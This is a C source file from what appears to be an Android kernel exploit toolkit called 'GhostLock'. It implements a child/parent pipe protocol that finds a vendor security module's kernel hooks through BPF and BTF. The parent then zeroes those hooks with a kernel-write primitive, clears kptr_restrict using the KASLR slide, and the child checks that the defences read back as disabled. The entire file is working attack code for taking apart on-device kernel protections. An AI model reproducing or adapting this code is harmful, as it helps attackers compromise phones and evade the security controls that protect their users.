/* GhostLock — shared vivo hooks_defend neutralisation driver.
 *
 * See guard_driver.h.  The child owns BTF+BPF discovery and readback; the
 * parent owns the route's kernel-write primitive.  The message protocol is
 * carried over the two existing pipes (st_fd child->parent, go_fd
 * parent->child).
 */
#include "guard/guard_driver.h"

#include <errno.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#define HD_MSG_MAGIC 0x48444e53u
enum {
    HD_MSG_PLAN = 1,
    HD_MSG_RETRY = 2,
    HD_MSG_DONE = 3,
    HD_MSG_ACK = 4,
    HD_MSG_FAIL = 5,
    HD_MSG_SKIP = 6,
    HD_MSG_NEED_KPTR = 7,
};

struct hd_msg_hdr {
    uint32_t magic, kind, count;
};

struct hd_msg_target {
    uint64_t addr;
    char what[HD_WHAT_LEN];
};

struct hd_ack_msg {
    uint32_t magic, kind, count;
};

struct gd_log {
    guard_driver_log_fn fn;
    void *opaque;
};

static void gd_say(const struct gd_log *log, const char *fmt, ...)
{
    char line[640];
    va_list ap;

    if (!log || !log->fn)
        return;
    va_start(ap, fmt);
    vsnprintf(line, sizeof line, fmt, ap);
    va_end(ap);
    log->fn(log->opaque, line);
}

static void gd_hd_log(void *opaque, const char *line)
{
    const struct gd_log *log = (const struct gd_log *)opaque;

    gd_say(log, "[guard] %s", line);
}

static int gd_pipe_write_all(int fd, const void *buf, size_t len)
{
    const unsigned char *p = (const unsigned char *)buf;

    while (len) {
        ssize_t n = write(fd, p, len);

        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            return -1;
        p += (size_t)n;
        len -= (size_t)n;
    }
    return 0;
}

static int gd_pipe_read_all(int fd, void *buf, size_t len)
{
    unsigned char *p = (unsigned char *)buf;

    while (len) {
        ssize_t n = read(fd, p, len);

        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            return -1;
        p += (size_t)n;
        len -= (size_t)n;
    }
    return 0;
}

static int gd_send_msg(int fd, uint32_t kind, const struct hd_targets *t,
                       const int *need, int nneed)
{
    struct hd_msg_hdr h;
    int i, sent = 0;

    h.magic = HD_MSG_MAGIC;
    h.kind = kind;
    h.count = (uint32_t)nneed;
    if (gd_pipe_write_all(fd, &h, sizeof h) != 0)
        return -1;
    for (i = 0; t && i < t->count && sent < nneed; i++) {
        struct hd_msg_target m;

        if (need && !need[i])
            continue;
        memset(&m, 0, sizeof m);
        m.addr = t->v[i].addr;
        snprintf(m.what, sizeof m.what, "%s", t->v[i].what);
        if (gd_pipe_write_all(fd, &m, sizeof m) != 0)
            return -1;
        sent++;
    }
    return sent == nneed ? 0 : -1;
}

static int gd_wait_ack(int fd)
{
    struct hd_ack_msg a;

    if (gd_pipe_read_all(fd, &a, sizeof a) != 0)
        return -1;
    if (a.magic != HD_MSG_MAGIC || a.kind != HD_MSG_ACK)
        return -1;
    return a.count == 0 ? 0 : -1;
}

int guard_driver_child_run(int st_fd, int go_fd,
                           const struct guard_driver_child_config *cfg)
{
    struct gd_log log;
    struct hd_ctx ctx;
    struct hd_targets targets;
    char err[HD_ERR_LEN];
    int need[HD_MAX_TARGETS];
    int i, round, bad, lookup_rc, attempt;
    unsigned options;
    int rc = -1;

    if (!cfg || !cfg->module_name)
        return -1;
    log.fn = cfg->log;
    log.opaque = cfg->log_opaque;
    options = cfg->options;

    if (cfg->auto_mode) {
        char why[160] = "";
        int en = hd_auto_enable(cfg->module_name, why, sizeof why);

        gd_say(&log, "[+] guard child auto: enable=%d reason=%s", en, why);
        if (!en) {
            struct hd_msg_hdr h = {HD_MSG_MAGIC, HD_MSG_SKIP, 0};

            gd_say(&log,
                   "[+] guard: auto skipped (unarmed/absent); continuing");
            if (gd_pipe_write_all(st_fd, &h, sizeof h) != 0 ||
                gd_wait_ack(go_fd) != 0) {
                gd_say(&log, "[-] guard: auto skip handshake failed");
                return -1;
            }
            return 0;
        }
    }

    gd_say(&log, "[+] guard: child handshake start");
    memset(&ctx, 0, sizeof ctx);
    ctx.map_fd = -1;
    ctx.prog_fd = -1;
    if (hd_open(&ctx, err, sizeof err) != 0) {
        gd_say(&log, "[-] guard: open failed: %s", err);
        (void)gd_send_msg(st_fd, HD_MSG_FAIL, NULL, NULL, 0);
        return -1;
    }
    hd_set_log(&ctx, gd_hd_log, &log);

    /* The fake-root child is full-cap/permissive, but bpf_kallsyms_lookup_name
     * still requires kptr_restrict <= 1 (CAP_SYSLOG satisfies case 1, case 2
     * rejects everyone).  Try the lookup; on -EPERM ask the parent to zero the
     * optional kernel.symbols.kptr_restrict target and retry immediately. */
    lookup_rc = -1;
    for (attempt = 0; attempt < 3; attempt++) {
        uint64_t probe_addr = 0;

        lookup_rc = hd_lookup(&ctx, "modules", &probe_addr);
        if (lookup_rc == 0)
            break;
        if (lookup_rc == -EPERM) {
            struct hd_msg_hdr h = {HD_MSG_MAGIC, HD_MSG_NEED_KPTR, 0};

            gd_say(&log,
                   "[!] guard: bpf kallsyms lookup blocked (attempt %d, "
                   "rc=%d); requesting kptr_restrict clear", attempt + 1,
                   lookup_rc);
            if (gd_pipe_write_all(st_fd, &h, sizeof h) != 0 ||
                gd_wait_ack(go_fd) != 0) {
                gd_say(&log,
                       "[-] guard: parent could not clear kptr_restrict "
                       "(profile needs kernel.symbols.kptr_restrict)");
                goto out;
            }
            continue;
        }
        break;
    }
    if (lookup_rc != 0) {
        gd_say(&log, "[-] guard: kallsyms modules lookup failed rc=%d",
               lookup_rc);
        goto out;
    }

    if (hd_discover(&ctx, cfg->module_name, options, &targets, err,
                    sizeof err) != 0) {
        gd_say(&log, "[-] guard: discover failed: %s", err);
        (void)gd_send_msg(st_fd, HD_MSG_FAIL, NULL, NULL, 0);
        goto out;
    }
    gd_say(&log,
           "[+] guard: plan %d target(s) kprobes=%d retprobes=%d notifier=%d "
           "tp=%d", targets.count, targets.guard_kprobes,
           targets.guard_retprobes, targets.guard_notifiers,
           targets.tracepoints);
    for (i = 0; i < targets.count; i++)
        gd_say(&log, "[+] guard: target[%d] %s @ %#llx", i,
               targets.v[i].what, (unsigned long long)targets.v[i].addr);

    for (i = 0; i < targets.count; i++)
        need[i] = 1;
    for (round = 0; round < 3; round++) {
        int nneed = 0;
        uint32_t kind = round ? HD_MSG_RETRY : HD_MSG_PLAN;

        for (i = 0; i < targets.count; i++)
            if (need[i])
                nneed++;
        if (!nneed)
            break;
        if (gd_send_msg(st_fd, kind, &targets, need, nneed) != 0 ||
            gd_wait_ack(go_fd) != 0) {
            gd_say(&log, "[-] guard: handshake transport failed (round %d)",
                   round);
            goto out;
        }
        bad = 0;
        for (i = 0; i < targets.count; i++) {
            uint64_t v = 0;
            int r = hd_read64(&ctx, targets.v[i].addr, &v);

            if (r != 0 || v != 0) {
                need[i] = 1;
                bad++;
                gd_say(&log,
                       "[!] guard: verify round=%d FAIL [%d] %s @ %#llx "
                       "rc=%d val=%#llx", round, i, targets.v[i].what,
                       (unsigned long long)targets.v[i].addr, r,
                       (unsigned long long)v);
            } else {
                need[i] = 0;
                gd_say(&log, "[+] guard: verify round=%d ok   [%d] %s @ %#llx",
                       round, i, targets.v[i].what,
                       (unsigned long long)targets.v[i].addr);
            }
        }
        if (!bad) {
            gd_say(&log, "[+] guard: neutralised %d/%d target(s) verified zero",
                   targets.count, targets.count);
            break;
        }
    }
    for (bad = 0, i = 0; i < targets.count; i++)
        if (need[i])
            bad++;
    {
        struct hd_msg_hdr h = {HD_MSG_MAGIC, HD_MSG_DONE, (uint32_t)bad};

        if (gd_pipe_write_all(st_fd, &h, sizeof h) != 0 ||
            gd_wait_ack(go_fd) != 0) {
            gd_say(&log, "[-] guard: done handshake failed");
            goto out;
        }
    }
    if (bad == 0) {
        gd_say(&log, "[+] guard: neutralisation complete; continuing");
        rc = 0;
    }

out:
    hd_close(&ctx);
    return rc;
}

int guard_driver_parent_run(int st_fd, int go_fd,
                            const struct guard_driver_parent_config *cfg,
                            const struct kernel_write_primitive *prim)
{
    struct gd_log log;
    struct hd_msg_hdr h;
    struct hd_msg_target ents[HD_MAX_TARGETS];
    struct hd_ack_msg ack;

    if (!cfg || !prim || !prim->write_zero)
        return -1;
    log.fn = cfg->log;
    log.opaque = cfg->log_opaque;

    for (;;) {
        uint32_t i;

        if (gd_pipe_read_all(st_fd, &h, sizeof h) != 0) {
            gd_say(&log, "[-] guard: parent read header failed");
            return -1;
        }
        if (h.magic != HD_MSG_MAGIC || h.count > HD_MAX_TARGETS) {
            gd_say(&log, "[-] guard: bad message magic=%#x kind=%u count=%u",
                   h.magic, h.kind, h.count);
            return -1;
        }
        if (h.kind == HD_MSG_FAIL) {
            gd_say(&log, "[-] guard: child reported discovery/open failure");
            return -1;
        }
        if (h.kind == HD_MSG_SKIP) {
            gd_say(&log,
                   "[+] guard: child skipped neutralisation (unarmed/absent)");
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent skip ack failed");
                return -1;
            }
            return 0;
        }
        if (h.kind == HD_MSG_NEED_KPTR) {
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (!cfg->kptr_restrict) {
                gd_say(&log,
                       "[-] guard: child needs kptr_restrict cleared but the "
                       "profile lacks kernel.symbols.kptr_restrict");
                ack.count = 1;
            } else if (!cfg->kptr_direct && !cfg->slide) {
                gd_say(&log,
                       "[-] guard: no KASLR slide for the kptr_restrict target");
                ack.count = 2;
            } else {
                uint64_t target = cfg->kptr_direct
                                          ? cfg->kptr_restrict
                                          : cfg->kptr_restrict + cfg->slide;

                gd_say(&log, "[+] guard: kptr_restrict target=%#llx",
                       (unsigned long long)target);
                if (prim->write_zero(prim->ctx, target, "kptr_restrict") != 0) {
                    gd_say(&log,
                           "[!] guard: kptr_restrict write exhausted retries");
                    ack.count = 2;
                } else {
                    gd_say(&log, "[+] guard: kptr_restrict cleared");
                }
            }
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent kptr ack failed");
                return -1;
            }
            continue;
        }
        if (h.kind == HD_MSG_PLAN || h.kind == HD_MSG_RETRY) {
            if (h.count &&
                gd_pipe_read_all(st_fd, ents,
                                 (size_t)h.count * sizeof ents[0]) != 0) {
                gd_say(&log, "[-] guard: parent read targets failed");
                return -1;
            }
            gd_say(&log, "[+] guard: parent planting %u target(s) kind=%s",
                   h.count, h.kind == HD_MSG_PLAN ? "plan" : "retry");
            for (i = 0; i < h.count; i++) {
                gd_say(&log, "[+] guard: plant [%u] %s @ %#llx", i,
                       ents[i].what, (unsigned long long)ents[i].addr);
                if (prim->write_zero(prim->ctx, ents[i].addr, ents[i].what) !=
                    0)
                    gd_say(&log,
                           "[!] guard: plant %s @ %#llx exhausted retries",
                           ents[i].what, (unsigned long long)ents[i].addr);
            }
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent ack failed");
                return -1;
            }
            continue;
        }
        if (h.kind == HD_MSG_DONE) {
            gd_say(&log, "[+] guard: child done bad=%u", h.count);
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent final ack failed");
                return -1;
            }
            return h.count ? -1 : 0;
        }
        gd_say(&log, "[-] guard: unknown message kind %u", h.kind);
        return -1;
    }
}
